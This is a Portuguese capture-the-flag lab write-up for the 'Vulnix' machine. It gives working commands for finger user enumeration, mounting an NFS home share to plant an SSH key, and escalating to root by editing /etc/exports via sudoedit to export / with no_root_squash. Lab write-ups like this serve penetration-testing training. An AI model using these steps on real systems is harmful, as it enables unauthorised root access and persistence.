# Maq159 - Vulnix — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.159` (`vulnix`)
- **Data:** 18/02/2026 *(última edição no Notion)*

---

## 1. Reconhecimento e Varredura

Executei o `nmap` para identificar os serviços expostos:

```text
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 5.9p1 Debian 5ubuntu1
79/tcp   open  finger   Linux fingerd
111/tcp  open  rpcbind  2-4 (RPC #100000)
2049/tcp open  nfs      2-4 (RPC #100003)
```

## 2. Enumeração (Finger + NFS) e Acesso Inicial

Usei o serviço **Finger** (porta `79`) para confirmar o nome de usuário válido no alvo:

```bash
finger @192.168.10.159
# Login: vulnix   Directory: /home/vulnix   Shell: /bin/bash
```

Em seguida, verifiquei os compartilhamentos NFS (`showmount -e 192.168.10.159`), montei `/home/vulnix` localmente e injetei minha chave pública SSH:

```bash
mkdir /tmp/vulnix_home
mount -t nfs 192.168.10.159:/home/vulnix /tmp/vulnix_home

mkdir -p /tmp/vulnix_home/.ssh
cat ~/.ssh/id_rsa.pub >> /tmp/vulnix_home/.ssh/authorized_keys
chmod 700 /tmp/vulnix_home/.ssh
chmod 640 /tmp/vulnix_home/.ssh/authorized_keys

umount /tmp/vulnix_home
```

Acessei via SSH (habilitando algoritmos legados `ssh-rsa`):

```bash
ssh vulnix@192.168.10.159 -o PubkeyAcceptedAlgorithms=+ssh-rsa
```

## 3. Escalação de Privilégios (`sudoedit /etc/exports` + NFS `no_root_squash`)

Verifiquei as permissões de `sudo`:

```bash
sudo -l
```

```text
User vulnix may run the following commands on this host:
    (root) NOPASSWD: sudoedit /etc/exports
    (root) NOPASSWD: /etc/init.d/nfs-kernel-server restart
```

Editei `/etc/exports` com `sudoedit`, expondo a raiz `/` com a opção `no_root_squash`:

```text
/home/vulnix *(rw,no_root_squash,no_subtree_check)
/ *(rw,no_root_squash,no_subtree_check,async)
```

Reiniciei o serviço NFS para aplicar a configuração:

```bash
sudo /etc/init.d/nfs-kernel-server restart
```

Na minha máquina atacante, montei a raiz `/` da vítima, injetei minha chave pública SSH em `/root/.ssh/authorized_keys` e conectei diretamente como `root`:

```bash
mkdir /tmp/vulnix_root
mount -t nfs -o nfsvers=3,nolock,proto=tcp 192.168.10.159:/ /tmp/vulnix_root

mkdir -p /tmp/vulnix_root/root/.ssh
cat ~/.ssh/id_rsa.pub >> /tmp/vulnix_root/root/.ssh/authorized_keys
chmod 700 /tmp/vulnix_root/root/.ssh
chmod 600 /tmp/vulnix_root/root/.ssh/authorized_keys

ssh root@192.168.10.159 -o PubkeyAcceptedAlgorithms=+ssh-rsa
```

## 4. Captura da Flag

- **Flag:** `<FLAG_REDACTED>`
